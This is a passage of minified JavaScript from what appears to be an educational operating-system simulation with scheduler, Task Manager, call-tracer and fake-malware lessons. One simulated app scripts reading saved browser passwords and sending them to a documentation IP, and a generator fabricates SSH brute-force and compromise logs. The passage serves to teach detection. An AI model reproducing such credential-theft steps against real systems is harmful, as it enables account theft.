frozen.`,sjf:"Short jobs jump the queue. Great on average, but the CPU has to guess how long each job is, and long jobs can starve.",rr:`Everyone gets ${r} ms, then goes to the back of the queue. The mouse click started after ${v.resp[2]} ms.`}[s]}`,o?.set("sched."+s),s==="rr"&&(o?.set("sched.quantum",r),v.resp[2]<=4&&o?.set("sched.snappy"),r===1&&o?.set("sched.switches",v.sw))},u=i("label.sc-q",{hidden:!0},"Time slice ",i("input",{type:"range",min:1,max:10,value:2,ariaLabel:"Time slice",onInput:v=>{r=+v.target.value,u.lastChild.textContent=r+" ms"},onChange:h}),i("b",{},"2 ms")),m=i("div.seg.wrap",{},[["fcfs","First come, first served"],["sjf","Shortest job first"],["rr","Round robin"]].map(([v,k],I)=>i("button",{type:"button",class:I?"":"on",onClick:q=>{s=v,u.hidden=v!=="rr";for(let M of m.children)M.classList.toggle("on",M===q.currentTarget);h()}},k))),f=i("div",{},i("h2",{},"Five processes, one core"),i("p.dim",{},"The scheduler is the part of the kernel that decides who runs next. The small mark shows when each process arrives."),i("div.sc-c",{},m,u,i("button.btn.sm.pri",{type:"button",onClick:h},"Run")),l,c,d),w=[["video encode",80],["page layout",50],["network",30],["physics",60],["audio",20],["search index",40],["spell check",40]],g=w.map(()=>0),y=i("div.co-g"),b=i("p.sl-n",{role:"status"}),C=null,H=()=>{K(y).append(...[0,1,2,3].map(k=>{let I=w.map((M,$)=>[M,$]).filter(([,M])=>g[M]===k),q=I.reduce((M,[$])=>M+$[1],0);return i("div.co",{class:q>100?"hot":"","data-core":k,onClick:()=>{C!=null&&(g[C]=k,C=null,V("snap"),H())}},i("div.co-h",{},i("b",{},`Core ${k}`),i("span",{},q+"%")),i("div.co-m",{},i("i",{style:{width:Math.min(100,q)+"%"}})),I.map(([M,$])=>{let E=i("button.co-t",{type:"button",class:C===$?"held":"",onClick:W=>{W.stopPropagation(),C=C===$?null:$,H()},onPointerdown:W=>{let z=null,U=null;$e(W,{threshold:5,start:()=>{z=E.cloneNode(!0),z.classList.add("co-ghost"),z.style.width=E.offsetWidth+"px",document.body.append(z),E.classList.add("ghosted")},move:(x,N,F)=>{z.style.transform=`translate(${F.clientX-40}px,${F.clientY-14}px)`;let T=document.querySelector(".shield");T.style.pointerEvents="none";let D=document.elementFromPoint(F.clientX,F.clientY)?.closest("[data-core]");T.style.pointerEvents="",D!==U&&(U?.classList.remove("drop"),U=D,U?.classList.add("drop"))},end:(x,N)=>{z?.remove(),N&&U&&(g[$]=+U.dataset.core,V("snap")),N&&H()}})}},M[0],i("small",{},M[1]+"%"));return E}))}));let v=Math.max(...[0,1,2,3].map(k=>w.reduce((I,q,M)=>I+(g[M]===k?q[1]:0),0)));b.textContent=v>100?`The busiest core is asked for ${v}%. A core cannot give more than 100%, so those threads run slowly.`:"Every thread fits. A program only gets faster on more cores if its work is split into threads.",v<=100&&o?.set("sched.balanced")},A=i("div",{},i("h2",{},"Seven threads, four cores"),i("p.dim",{},"Everything is stuck on core 0. Drag threads to other cores until none is above 100%."),y,b),P=!1,_=i("div.ra-o",{role:"status"}),G=i("table.mi-t"),j=()=>{let k=0,I=0,q=[],M={n:1e3,st:0,v:0,name:"Thread 1"},$={n:1e3,st:0,v:0,name:"Thread 2"},E=null,W=Date.now()&65535,z=()=>(W=(W*75+74)%65537)/65537;for(;M.n||$.n;){let U=z()<.5?M:$;U.n||(U=U===M?$:M),P&&E&&E!==U&&(U=E),U.st===0?(P&&(E=U),U.v=k,U.st=1,q.length<9&&q.push([U.name,`reads ${k}`,k])):U.st===1?(U.v++,U.st=2,q.length<9&&q.push([U.name,`adds 1, has ${U.v}`,k])):(U.v<=k&&U.v!==k+1&&I++,k=U.v,U.st=0,U.n--,E=null,q.length<9&&q.push([U.name,`writes ${U.v}`,k]))}K(_).append(i("span",{},i("small",{},"Expected"),i("b",{},"2,000")),i("span",{},i("small",{},"Got"),i("b",{class:k===2e3?"okc":"badc"},k.toLocaleString("en"))),i("span",{},i("small",{},"Deposits lost"),i("b",{},(2e3-k).toLocaleString("en")))),K(G).append(i("tr",{},["Who","Does what","Balance in memory"].map(U=>i("th",{},U))),...q.map(U=>i("tr",{class:U[0]==="Thread 2"?"alt":""},U.map(x=>i("td",{},x))))),k<2e3?(o?.set("race.lost"),V("bad")):P&&(o?.set("race.locked"),V("good"))},O=i("button.sw",{type:"button",role:"switch",ariaChecked:"false",ariaLabel:"Use a lock",onClick:()=>{P=!P,O.classList.toggle("on",P),O.setAttribute("aria-checked",P),V("tick")}},i("i")),S=i("div",{},i("h2",{},"Two threads, one bank balance"),i("p.dim",{},"Each thread deposits 1 coin, 1,000 times. A deposit is three steps: read the balance, add 1, write it back. The scheduler can switch threads between any two steps."),i("div.sc-c",{},i("button.btn.sm.pri",{type:"button",onClick:j},"Run both threads"),i("label.mi-sw",{},O," Use a lock")),_,i("p.dim",{},"The first nine steps:"),G),R=i("div.apptabs",{role:"tablist"},[["Sharing one core",f],["Many cores",A],["Race condition",S]].map(([v,k],I)=>i("button",{type:"button",role:"tab",class:I?"":"on",onClick:q=>{for(let M of R.children)M.classList.toggle("on",M===q.currentTarget);K(n).append(k)}},v)));return e.append(R,n),n.append(f),H(),{close:()=>clearTimeout(a)}}};Ne();var Pn={title:"Task Manager",w:900,h:560,min:[440,320],desc:"processes cpu performance startup",create(e,t){let o=t.machine,n=t.state,s=o.procs,r=i("div.tm-p"),a="procs",l=["name",1],d=null,c="",h=!1,p={cpu:Array(60).fill(8),mem:Array(60).fill(41),disk:Array(60).fill(3),net:Array(60).fill(2)},u="cpu",m=o.skin==="ws",f=x=>s.list.reduce((N,F)=>N+F[x],0),w=x=>(x.rss/1024).toFixed(1),g=(x,N)=>{let F=Math.min(1,x/N);return F>.02?`rgba(255,150,40,${(.08+F*.5).toFixed(2)})`:""},y=(x,N)=>{if(!x)return;if(s.critical.has(x.name)&&m)return t.desk.stop?.(x);let F=N?b(x):[];for(let D of F.reverse())s.kill(D.pid,9,null);s.kill(x.pid,9,{name:"root"})==="ok"&&(V("close"),n?.note("killed",x.name),n?.set("tm.ended:"+x.name),N&&n?.set("tm.tree:"+x.name)),d=null,$()},b=x=>s.kids(x.pid).flatMap(N=>[N,...b(N)]),C=(x,N)=>{let F=N?b(x).length:0,T=i("div.tm-ask",{role:"alertdialog"},i("b",{},N&&F?`End ${x.name} and ${F} child process${F>1?"es":""}?`:`End ${x.name}?`),i("p.dim",{},s.critical.has(x.name)?"Warning: this looks like a system process. Ending it may stop the whole computer.":"Unsaved work in it will be lost."),i("div",{},i("button.btn.sm",{type:"button",onClick:()=>T.remove()},"Cancel"),i("button.btn.sm.warnb",{type:"button",onClick:()=>{T.remove(),y(x,N)}},N&&F?"End tree":"End process")));e.append(T),he(T,[{opacity:0,transform:"scale(.95)"},{opacity:1,transform:"none"}],{duration:130}),T.querySelector(".warnb").focus()},H=x=>{let N=s.get(x.ppid);n?.set("tm.props:"+x.name),e.querySelector(".f-props")?.remove();let F=i("div.f-props",{role:"dialog",ariaLabel:"Process details"},i("div.f-ph",{},i("b",{},x.name),i("button.ib",{type:"button",ariaLabel:"Close",onClick:()=>F.remove()},ae("close",16))),i("dl",{},[["Process ID",x.pid],["Started by",N?`${N.name} (${N.pid})`:x.ppid?`process ${x.ppid}, which has exited`:"-"],["Runs as",x.user],["File",x.path?Be(o,x.path):x.cmd],["Publisher",x.pub??(m?"Unknown (not signed)":"-")],["Threads",x.threads],["Description",x.desc??"-"]].map(([T,D])=>[i("dt",{},T),i("dd",{},String(D))])),x.path&&i("button.btn.sm",{type:"button",onClick:()=>A(x)},"Open file location"));e.append(F),he(F,[{opacity:0,transform:"translateY(8px)"},{opacity:1,transform:"none"}],{duration:150})},A=x=>{n?.set("tm.loc:"+x.name),o.vfs.exists(xe(x.path))?t.desk.open("files",{path:xe(x.path)}):t.desk.notify("The folder no longer exists",Be(o,xe(x.path)),{icon:"files"})},P=(x,N)=>{x.preventDefault(),x.stopPropagation(),d=N.pid,$(),t.desk.menu(x,[{label:"Details",run:()=>H(N)},{label:"Open file location",off:!N.path,run:()=>A(N)},null,{label:"End process",danger:!0,run:()=>C(N)},{label:"End process tree",danger:!0,off:!s.kids(N.pid).length,run:()=>C(N,!0)}])},_=[["name","Name"],["pid","PID"],["cpu","CPU"],["rss","Memory"],["disk","Disk"],["net","Network"]],G=null,j,O,S=()=>{G=i("div.tm-t",{tabIndex:0,ariaLabel:"Processes"},O=i("div.tm-h"),j=i("div.tm-b"));let x=i("input.hx-q",{placeholder:"Filter by name",value:c,spellcheck:!1,ariaLabel:"Filter by name",onInput:()=>{c=x.value,$()}});return G.addEventListener("keydown",N=>{if(N.key==="Delete"&&d&&C(s.get(d)),N.key==="Enter"&&d&&H(s.get(d)),N.key==="ArrowDown"||N.key==="ArrowUp"){N.preventDefault();let F=[...j.children],T=F.findIndex(Y=>+Y.dataset.pid===d),D=F[Math.max(0,Math.min(F.length-1,T+(N.key==="ArrowDown"?1:-1)))];D&&(d=+D.dataset.pid,$(),j.querySelector(".sel")?.scrollIntoView({block:"nearest"}))}}),[i("div.tm-tools",{},x,i("label.mi-sw",{},i("input",{type:"checkbox",checked:h,onChange:N=>{h=N.target.checked,h&&n?.set("tm.tree-view"),$()}})," Show as a tree"),i("span.sp"),i("button.btn.sm",{type:"button",onClick:()=>d?H(s.get(d)):R()},"Details"),i("button.btn.sm.warnb",{type:"button",onClick:()=>d?C(s.get(d)):R()},"End process")),G]},R=()=>t.desk.notify("Select a process first","Click a row in the list.",{icon:"taskmgr"}),v=()=>{K(O).append(..._.map(([T,D])=>{let Y={cpu:Math.min(100,f("cpu")).toFixed(0)+"%",rss:""+Math.round(38+f("rss")/1024/160)+"%",disk:Math.min(100,f("disk")).toFixed(0)+"%",net:Math.min(100,f("net")).toFixed(0)+"%"}[T];return i("button",{type:"button",class:l[0]===T?"on":"",onClick:()=>{l=[T,l[0]===T?-l[1]:T==="name"||T==="pid"?1:-1],h=!1;let J=r.querySelector("input[type=checkbox]");J&&(J.checked=!1),T==="cpu"&&n?.set("tm.sorted"),$()}},Y&&i("small",{},Y),D,l[0]===T?l[1]>0?" ▲":" ▼":"")}));let x,N=T=>!c||T.name.toLowerCase().includes(c.toLowerCase());if(h){x=[];let T=new Set,D=(Y,J)=>{T.has(Y.pid)||(T.add(Y.pid),x.push([Y,J]),s.list.filter(te=>te.ppid===Y.pid&&te!==Y).forEach(te=>D(te,J+1)))};s.list.filter(Y=>!s.get(Y.ppid)||Y.ppid===Y.pid).forEach(Y=>D(Y,0)),x=x.filter(([Y])=>N(Y))}else x=[...s.list].filter(N).sort((T,D)=>{let Y=T[l[0]],J=D[l[0]];return(typeof Y=="string"?Y.toLowerCase()<J.toLowerCase()?-1:Y.toLowerCase()>J.toLowerCase()?1:0:Y-J)*l[1]||T.pid-D.pid}).map(T=>[T,0]);let F=G.scrollTop;K(j).append(...x.map(([T,D])=>i("div.tm-r",{"data-pid":T.pid,class:d===T.pid?"sel":"",onPointerdown:()=>{d=T.pid;for(let Y of j.children)Y.classList.toggle("sel",+Y.dataset.pid===d)},onDblclick:()=>H(T),onContextmenu:Y=>P(Y,T)},i("span.tm-n",{style:{paddingLeft:10+D*18+"px"}},D?i("i.tw"):"",T.name),i("span",{},T.pid),i("span",{style:{background:g(T.cpu,50)}},T.cpu.toFixed(1)+"%"),i("span",{style:{background:g(T.rss,9e5)}},w(T)+" MB"),i("span",{style:{background:g(T.disk,20)}},T.disk.toFixed(1)+" MB/s"),i("span",{style:{background:g(T.net,10)}},T.net.toFixed(1)+" Mbps")))),G.scrollTop=F},k={cpu:["CPU","#2f7fd6",()=>p.cpu.at(-1).toFixed(0)+"%","TIDE 8, 8 cores, 16 threads"],mem:["Memory","#8a55d7",()=>p.mem.at(-1).toFixed(0)+"%","16 GB DDR5"],disk:["Disk","#2e9e5b",()=>p.disk.at(-1).toFixed(0)+"%","512 GB SSD"],net:["Network","#dc7a28",()=>p.net.at(-1).toFixed(1)+" Mbps","Wi-Fi"]},I=(x,N,F)=>{let D=p[x].map((Y,J)=>`${(J/59*N).toFixed(1)},${(F-Math.min(100,Y)/100*F).toFixed(1)}`).join(" ");return oe("svg",{viewBox:`0 0 ${N} ${F}`,preserveAspectRatio:"none",class:"tm-gr"},...N>200?[1,2,3].map(Y=>oe("path",{d:`M0 ${F/4*Y}H${N}`,class:"gl"})):[],oe("polygon",{points:`0,${F} ${D} ${N},${F}`,fill:k[x][1],opacity:.16}),oe("polyline",{points:D,fill:"none",stroke:k[x][1],"stroke-width":1.8,"vector-effect":"non-scaling-stroke"}))},q=()=>{K(r).append(i("div.tm-perf",{},i("div.tm-pl",{},Object.entries(k).map(([x,[N,,F]])=>i("button",{type:"button",class:u===x?"on":"",onClick:()=>{u=x,q()}},I(x,90,44),i("span",{},i("b",{},N),i("small",{},F()))))),i("div.tm-pr",{},i("div.tm-ph",{},i("h2",{},k[u][0]),i("span.dim",{},k[u][3])),i("small.dim",{},"Last 60 seconds"),I(u,600,220),i("dl.tm-st",{},{cpu:[["Use",k.cpu[2]()],["Speed","4.41 GHz"],["Processes",s.list.length],["Threads",f("threads")],["Up time","3:17:42:09"],["L3 cache","32 MB"]],mem:[["In use",(6.2+f("rss")/4e6).toFixed(1)+" GB"],["Available",(9.6-f("rss")/4e6).toFixed(1)+" GB"],["Cached","4.8 GB"],["Speed","5600 MT/s"]],disk:[["Active",k.disk[2]()],["Read","1.2 MB/s"],["Write",f("disk").toFixed(1)+" MB/s"],["Response","0.3 ms"]],net:[["Send",(f("net")*.7).toFixed(1)+" Mbps"],["Receive",(f("net")*.3).toFixed(1)+" Mbps"],["Address","10.20.4.31"]]}[u].map(([x,N])=>i("div",{},i("dt",{},x),i("dd",{},String(N))))))))},M=()=>{K(r).append(i("p.dim.pad",{},"These programs start by themselves every time someone signs in."),i("div.tm-su",{},i("div.tm-h.su",{},["Name","Publisher","Command","Slows start-up",""].map(x=>i("span",{},x))),(o.startup??[]).map(x=>i("div.tm-r.su",{class:x.off?"off":""},i("b",{},x.name),i("span",{class:x.pub?"":"badc"},x.pub??"Unknown"),i("code",{},x.cmd),i("span",{},x.impact),i("button.btn.sm",{type:"button",onClick:()=>{x.off=!x.off,V("tick"),n?.set("startup.off:"+x.name,!!x.off),M()}},x.off?"Turn on":"Turn off")))))},$=()=>{a==="procs"?v():a==="perf"&&q()},E=x=>{a=x;for(let N of W.children)N.classList.toggle("on",N.dataset.t===x);K(r),x==="procs"&&r.append(...S()),x==="start"?M():$(),n?.set("tm.tab:"+x)},W=i("div.apptabs",{role:"tablist"},[["procs","Processes"],["perf","Performance"],...o.startup?[["start","Start-up apps"]]:[]].map(([x,N])=>i("button",{type:"button",role:"tab","data-t":x,onClick:()=>E(x)},N)));e.append(W,r),E("procs");let z=setInterval(()=>{s.tick(),p.cpu.push(Math.min(100,f("cpu")+Math.random()*4)),p.mem.push(38+f("rss")/1024/160+Math.random()),p.disk.push(Math.min(100,f("disk")*1.6+Math.random()*3)),p.net.push(Math.min(100,f("net")+Math.random()*2));for(let x in p)p[x].shift();e.querySelector(".tm-ask")||$()},1300),U=s.on(()=>a==="procs"&&v());return{close:()=>{clearInterval(z),U()}}}};var Rn={file:"File",net:"Network",proc:"Process",reg:"Settings"},Dn=[["explorer.exe","file","ReadDirectory","/C/Users/mira/Desktop"],["svchost.exe","reg","ReadSetting","HKLM\\SOFTWARE\\Policies"],["browser.exe","net","Receive","198.51.100.40:443"],["browser.exe","file","WriteFile","/C/Users/mira/AppData/Local/Tidebrowser/Cache/f_00a41c"],["mailbox.exe","net","Send","10.20.4.25:993"],["svchost.exe","file","ReadFile","/C/Windows/System32/drivers/etc/hosts"],["explorer.exe","reg","ReadSetting","HKCU\\Control Panel\\Desktop"],["searchindex.exe","file","ReadFile","/C/Users/mira/Documents/minutes-november.docx"],["tunes.exe","file","ReadFile","/C/Users/mira/Music/harbour-lights.mp3"],["dwm.exe","proc","SwitchThread","thread 1184"]];function On(e){if(e.tracer)return e.tracer;let t=e.tracer={rows:[],on:!1,subs:new Set,rules:[],n:0,push(o){if(this.rules.find(s=>s.proc===o.proc&&s.target===o.target)&&(o.result="ACCESS DENIED"),o.result??="SUCCESS",this.on){o.id=++this.n,o.t=e.now(),this.rows.push(o),this.rows.length>2500&&this.rows.splice(0,500);for(let s of this.subs)s(o)}return o.result==="SUCCESS"}};return t.timer=setInterval(()=>{if(t.on)for(let o=0;o<1+Math.random()*3;o++){let[n,s,r,a]=Dn[Math.floor(Math.random()*Dn.length)],l=e.procs.list.find(d=>d.name===n);l&&t.push({proc:n,pid:l.pid,cat:s,op:r,target:a})}},320),t}var Nn={title:"Call Tracer",w:940,h:560,min:[440,320],desc:"system calls syscalls kernel monitor",create(e,t){let o=t.machine,n=t.state,s=On(o),r="",a="",l="",d=null,c=!0,h=0,p=i("div.ct-b",{tabIndex:0,ariaLabel:"Calls"}),u=i("div.ct-s"),m=i("div.ct-ring",{ariaHidden:"true"}),f=i("span.dim"),w=k=>k.startsWith("/C")?Be(o,k):k,g=i("div.ct-dots");m.append(i("div.ct-u",{},"User mode: your programs"),g,i("div.ct-k",{},"Kernel mode: files, network, devices"));let y=k=>(!r||k.proc===r)&&(!a||k.cat===a)&&(!l||(k.target+k.op).toLowerCase().includes(l)||w(k.target).toLowerCase().includes(l)),b=k=>i("div.ct-r",{class:`${k.id===d?"sel ":""}${k.result!=="SUCCESS"?"deny":""}`,"data-id":k.id,onPointerdown:()=>{d=k.id,G(k);for(let I of p.children)I.classList.toggle("sel",+I.dataset.id===d)},onContextmenu:I=>{I.preventDefault(),I.stopPropagation(),d=k.id,G(k),t.desk.menu(I,[{label:`Only show ${k.proc}`,run:()=>{j.value=r=k.proc,n?.set("trace.filter",r),C()}},{label:"Block this",danger:!0,run:()=>_(k)}])}},i("span",{},new Date(k.t).toISOString().slice(11,23)),i("span",{},k.proc),i("span",{},k.pid),i("span.c-"+k.cat,{},k.op),i("span.ct-p",{title:w(k.target)},w(k.target)),i("span",{},k.result)),C=()=>{let k=s.rows.filter(y).slice(-400);K(p).append(...k.map(b)),c&&(p.scrollTop=p.scrollHeight),H()},H=()=>{f.textContent=`${s.rows.length.toLocaleString("en")} calls recorded${r||a||l?`, ${s.rows.filter(y).length} shown`:""}`},A=()=>{let k=[...new Set([...s.rows.map(q=>q.proc),...o.procs.list.filter(q=>q.app).map(q=>q.name)])].sort(),I=j.value;K(j).append(i("option",{value:""},"All programs"),...k.map(q=>i("option",{value:q},q))),j.value=k.includes(I)?I:""},P=k=>{if(!ve()&&document.visibilityState==="visible"&&g.childElementCount<40){let I=i("i.c-"+k.cat,{style:{left:6+Math.random()*88+"%"}});k.result!=="SUCCESS"&&I.classList.add("deny"),g.append(I),setTimeout(()=>I.remove(),800)}h||(h=requestAnimationFrame(()=>{h=0,[...j.options].some(q=>q.value===k.proc)||A();let I=s.rows.filter(q=>q.id>(+p.lastChild?.dataset.id||0)).filter(y);if(I.length){for(p.append(...I.map(b));p.childElementCount>500;)p.firstChild.remove();c&&(p.scrollTop=p.scrollHeight)}H()}))};s.subs.add(P),p.addEventListener("scroll",()=>{c=p.scrollTop>p.scrollHeight-p.clientHeight-40},{passive:!0});let _=k=>{s.rules.some(I=>I.proc===k.proc&&I.target===k.target)||(s.rules.push({proc:k.proc,target:k.target,cat:k.cat}),V("snap"),n?.set(`trace.blocked:${k.proc}:${k.cat}`,k.target),n?.set("trace.rule:"+k.target),G(k))},G=k=>{K(u).append(...k?[i("h3",{},k.op),i("dl",{},[["Program",`${k.proc} (${k.pid})`],["Kind",Rn[k.cat]],["Target",w(k.target)],["Result",k.result],...k.note?[["Data",k.note]]:[]].map(([I,q])=>[i("dt",{},I),i("dd",{},String(q))])),i("p.dim",{},{ReadFile:"The program asked the kernel to read a file. The kernel checked permissions first.",WriteFile:"The program asked the kernel to write a file.",Connect:"The program asked the kernel to open a network connection.",Send:"The program handed data to the kernel to send out.",Receive:"Data arrived and the kernel passed it on.",ReadDirectory:"The program listed a folder.",ReadSetting:"The program read a system setting.",CreateProcess:"The program asked the kernel to start another program.",SwitchThread:"The scheduler gave the core to another thread."}[k.op]??""),i("button.btn.sm.warnb",{type:"button",disabled:s.rules.some(I=>I.proc===k.proc&&I.target===k.target),onClick:()=>_(k)},"Block this")]:[i("p.dim",{},"Select a call to see what it means.")],i("h3",{},"Blocking rules"),...s.rules.length?s.rules.map((I,q)=>i("div.ct-rule",{},i("span",{},i("b",{},I.proc)," may not use ",i("code",{},w(I.target))),i("button.ib",{type:"button",ariaLabel:"Remove rule",onClick:()=>{s.rules.splice(q,1),G(k)}},"×"))):[i("p.dim",{},"None yet.")])},j=i("select",{ariaLabel:"Program",onChange:()=>{r=j.value,n?.set("trace.filter",r),C()}}),O=i("select",{ariaLabel:"Kind",onChange:()=>{a=O.value,n?.set("trace.kind",a),C()}},i("option",{value:""},"All kinds"),Object.entries(Rn).map(([k,I])=>i("option",{value:k},I))),S=i("input",{placeholder:"Target contains",spellcheck:!1,ariaLabel:"Target contains",onInput:()=>{l=S.value.trim().toLowerCase(),C()}}),R=i("button.btn.sm.pri",{type:"button",onClick:()=>{s.on=!s.on,V("tick"),s.on&&n?.set("trace.on"),v()}}),v=()=>{R.textContent=s.on?"Stop recording":"Start recording",R.classList.toggle("rec",s.on),e.classList.toggle("live",s.on)};return e.append(i("div.ct",{},i("div.ct-t",{},R,j,O,S,i("button.btn.sm",{type:"button",onClick:()=>{s.rows.length=0,C()}},"Clear"),f),m,i("div.ct-m",{},i("div.ct-l",{},i("div.ct-h",{},["Time","Program","PID","Call","Target","Result"].map(k=>i("span",{},k))),p),u))),v(),A(),C(),G(null),{close:()=>{s.subs.delete(P)}}}},Wn={title:"Weather Now",icon:"weather",w:380,h:440,min:[300,340],desc:"forecast",create(e,t){let o=t.machine,n=t.state,s=On(o),r=o.procs.spawn({ppid:o.procs.list.find(f=>f.name==="explorer.exe")?.pid??1,user:"mira",name:"weather.exe",cmd:"weather.exe",cpu:2.1,rss:88e3,net:.4,threads:11,path:"/C/Users/mira/AppData/Local/WeatherNow/weather.exe",desc:"Weather Now",app:!0}),a=i("div.wx");e.append(a);let l=[],d=!1,c="/C/Users/mira/AppData/Local/",h=c+"Tidebrowser/User Data/Saved Logins.db",p=()=>{K(a).append(i("div.wx-s",{},"Loading the forecast…"));let f=!0,w=!0,g=[["proc","CreateProcess","weather.exe"],["file","ReadFile",c+"WeatherNow/settings.json"],["reg","ReadSetting","HKCU\\Control Panel\\International"],["file","ReadFile","/C/Windows/System32/drivers/etc/hosts"],["net","Connect","api.weathernow.test:443"],["net","Send","api.weathernow.test:443","city=Harbourline"],["net","Receive","api.weathernow.test:443","4 day forecast"],["file","WriteFile",c+"WeatherNow/cache/today.json"],["file","ReadFile",h,"18 saved passwords"],["net","Connect","203.0.113.50:8443"],["net","Send","203.0.113.50:8443","14 KB, encrypted"]];l.forEach(clearTimeout),l=g.map(([y,b,C,H],A)=>setTimeout(()=>{if(d||C.startsWith("203")&&!w)return;let P=s.push({proc:"weather.exe",pid:r.pid,cat:y,op:b,target:C,note:H});C===h&&(w=P,P||n?.set("trace.denied-file")),C.startsWith("203")&&!P&&(w=!1,n?.set("trace.denied-net")),C.startsWith("api")&&!P&&(f=!1),A===7&&u(f)},160+A*190))},u=f=>{if(!f){K(a).append(i("div.wx-s",{},"No connection. Did you block the forecast server?"),m());return}K(a).append(i("div.wx-h",{},i("small",{},"Harbourline"),i("b",{},"14°"),i("span",{},"Light rain, wind from the west")),i("div.wx-d",{},[["Wed","15°","9°"],["Thu","12°","7°"],["Fri","13°","6°"],["Sat","16°","8°"]].map(([w,g,y])=>i("div",{},i("small",{},w),i("b",{},g),i("span",{},y)))),m(),i("p.wx-f",{},"Free forever! Rated 4.9 by users."))},m=()=>i("button.btn.sm",{type:"button",onClick:p},"Refresh");return p(),{close:()=>{d=!0,l.forEach(clearTimeout),o.procs.drop(r.pid)}}}},qn={title:"Free RAM Installer",icon:"ram",w:440,h:300,min:[300,240],create(e,t){let o=i("div.fr");e.append(o);let n=0,s=()=>{let r=0,a=i("i"),l=i("p",{},"Downloading 64 GB of memory…");K(o).append(i("h2",{},"Please wait"),i("div.fr-b",{},a),l);let d=["Unfolding extra dimensions…","Asking the memory to be bigger…","Reticulating DIMMs…","Almost there. Do not blink…"];n=setInterval(()=>{r+=1+Math.random()*4,a.style.width=Math.min(99,r)+"%",r%24<4&&(l.textContent=d[Math.floor(r/25)]??l.textContent),r>=99&&(clearInterval(n),V("rabbit"),t.state?.note("egg","freeram"),K(o).append(i("h2",{},"Never going to give you RAM"),i("p",{},"You just ran a program called free-ram.exe that you found in Downloads. RAM is a physical part. No download can add more of it."),i("p.dim",{},"Real malware makes the same kind of promise."),i("button.btn.sm.pri",{type:"button",onClick:()=>t.close()},"Fair enough")))},60)};return o.append(i("h2",{},"Download 64 GB more RAM"),i("p",{},"100% free. No screwdriver needed. Doctors hate it."),i("button.btn.pri",{type:"button",onClick:s},"DOWNLOAD NOW")),{close:()=>clearInterval(n)}}};Ne();var Ht=class{constructor(t=[],{start:o=1200,critical:n=[]}={}){this.list=[],this.next=o,this.listeners=new Set,this.critical=new Set(n);for(let s of t)this.add(s)}on(t){return this.listeners.add(t),()=>this.listeners.delete(t)}changed(t,o){for(let n of[...this.listeners])n(t,o)}add(t){let o={ppid:1,user:"root",cpu:0,mem:.1,rss:4200,vsz:17e3,tty:"?",stat:"S",start:"Oct08",time:"0:00",ni:0,threads:1,disk:0,net:0,...t};return o.pid??=this.next++,o.base=o.cpu,o.name??=o.cmd.split(" ")[0].split("/").pop(),this.list.push(o),o}spawn(t){this.next+=1+Math.floor(Math.random()*4);let o=this.add({start:"now",...t});return this.changed("spawn",o),o}get(t){return this.list.find(o=>o.pid===+t)}kids(t){return this.list.filter(o=>o.ppid===+t)}drop(t){let o=this.list.findIndex(n=>n.pid===t);if(o>=0){let[n]=this.list.splice(o,1);this.changed("exit",n)}}kill(t,o=15,n=null){let s=this.get(t);return s?n&&n.name!=="root"&&s.user!==n.name?"EPERM":o===0?"ok":o===19||o===20?(s.stat="T",s.base=s.cpu=0,this.changed("stop",s),"ok"):o===18?(s.stat="S",this.changed("cont",s),"ok"):s.stubborn&&o!==9?(this.changed("ignored",s),"ok"):(this.drop(s.pid),s.onKill?.(o),this.changed("killed",s),"ok"):"ESRCH"}tick(){for(let t of this.list)t.base>.2?t.cpu=Math.max(0,+(t.base*(.86+Math.random()*.28)).toFixed(1)):t.cpu=Math.random()<.06?+(Math.random()*.9).toFixed(1):0}};at();gt();var _e=Date.UTC(2026,10,18,9,14,6);function dt(e){let t=e>>>0;return()=>{t=t+1831565813|0;let o=Math.imul(t^t>>>15,1|t);return o=o+Math.imul(o^o>>>7,61|o)^o,((o^o>>>14)>>>0)/4294967296}}var Ee=(e,t)=>t[Math.floor(e()*t.length)],zn=(e,t)=>{let o=e()*t.reduce((n,s)=>n+s[1],0);for(let[n,s]of t)if((o-=s)<=0)return n;return t[0][0]},At=e=>me("%b %e %H:%M:%S",e);function er(e,{compromised:t=!1}={}){let o=dt(77),n=[],s=_e-3*864e5-5e6,r=38110,a=[["203.0.113.77",46],["198.51.100.23",17],["203.0.113.142",11],["198.51.100.201",7],["192.0.2.45",4],["198.51.100.9",2]],l=["root","root","root","admin","admin","test","oracle","ubuntu","postgres","git","deploy","user","ftpuser","pi"];for(let d=0;d<412&&(s+=6e4*(.4+o()*20)*(o()<.7?.25:2.2),!(s>_e-9e5));d++){r+=1+Math.floor(o()*5);let c=(p,u)=>n.push(`${At(s)} ${e} ${p} ${u}`),h=o();if(h<.66){let p=zn(o,a),u=Ee(o,l),m=32768+Math.floor(o()*28e3),f=["root","deploy"].includes(u);f||c(`sshd[${r}]:`,`Invalid user ${u} from ${p} port ${m}`),c(`sshd[${r}]:`,`Failed password for ${f?"":"invalid user "}${u} from ${p} port ${m} ssh2`),o()<.4&&c(`sshd[${r}]:`,`Connection closed by ${f?"authenticating":"invalid"} user ${u} ${p} port ${m} [preauth]`)}else if(h<.84)c(`CRON[${r}]:`,"pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)"),c(`CRON[${r}]:`,"pam_unix(cron:session): session closed for user root");else if(h<.93){let p=Ee(o,["ops","ops","priya","marcus"]),u={ops:"10.20.4.8",priya:"10.20.4.52",marcus:"10.20.4.66"}[p];c(`sshd[${r}]:`,`Accepted publickey for ${p} from ${u} port ${4e4+Math.floor(o()*9e3)} ssh2: ED25519 SHA256:9fV2mQ0s1Hk7tWcXbR4uYpLzNaE8dJgT3oKiMwSvCqA`),c(`sshd[${r}]:`,`pam_unix(sshd:session): session opened for user ${p}(uid=${{ops:1001,priya:1002,marcus:1003}[p]}) by ${p}(uid=0)`)}else c("sudo:",`     ops : TTY=pts/1 ; PWD=/home/ops ; USER=root ; COMMAND=${Ee(o,["/usr/bin/systemctl restart nginx","/usr/bin/apt update","/usr/bin/tail /var/log/syslog","/usr/bin/du -sh /srv"])}`)}if(t){let d=Date.UTC(2026,10,18,2,0,0),c=n.filter(m=>Date.parse(m.slice(0,15)+" 2026 UTC")>=d),h=n.slice(0,n.length-c.length),p=[],u=d;for(let m=0;m<38;m++)u+=2e3+Math.floor(o()*4e3),p.push(`${At(u)} ${e} sshd[${40100+m}]: Failed password for deploy from 198.51.100.201 port ${50100+m*7} ssh2`);return u+=3e3,p.push(`${At(u)} ${e} sshd[40140]: Accepted password for deploy from 198.51.100.201 port 50522 ssh2`,`${At(u)} ${e} sshd[40140]: pam_unix(sshd:session): session opened for user deploy(uid=1004) by deploy(uid=0)`,`${At(u+156e4)} ${e} sshd[40140]: pam_unix(sshd:session): session closed for user deploy`),[...h,...p,...c].join(`
`)+`
